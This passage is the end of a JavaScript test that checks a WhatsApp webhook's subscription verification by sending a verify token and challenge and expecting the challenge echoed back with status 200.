    const q = new URLSearchParams({ 'hub.mode': 'subscribe', 'hub.verify_token': verifyToken, 'hub.challenge': '987654' });
    const res = await fetch(`${o.WhatsAppWebhookUrl}?${q}`);
    expect({ status: res.status, body: await res.text() }).toEqual({ status: 200, body: '987654' });
  });
});
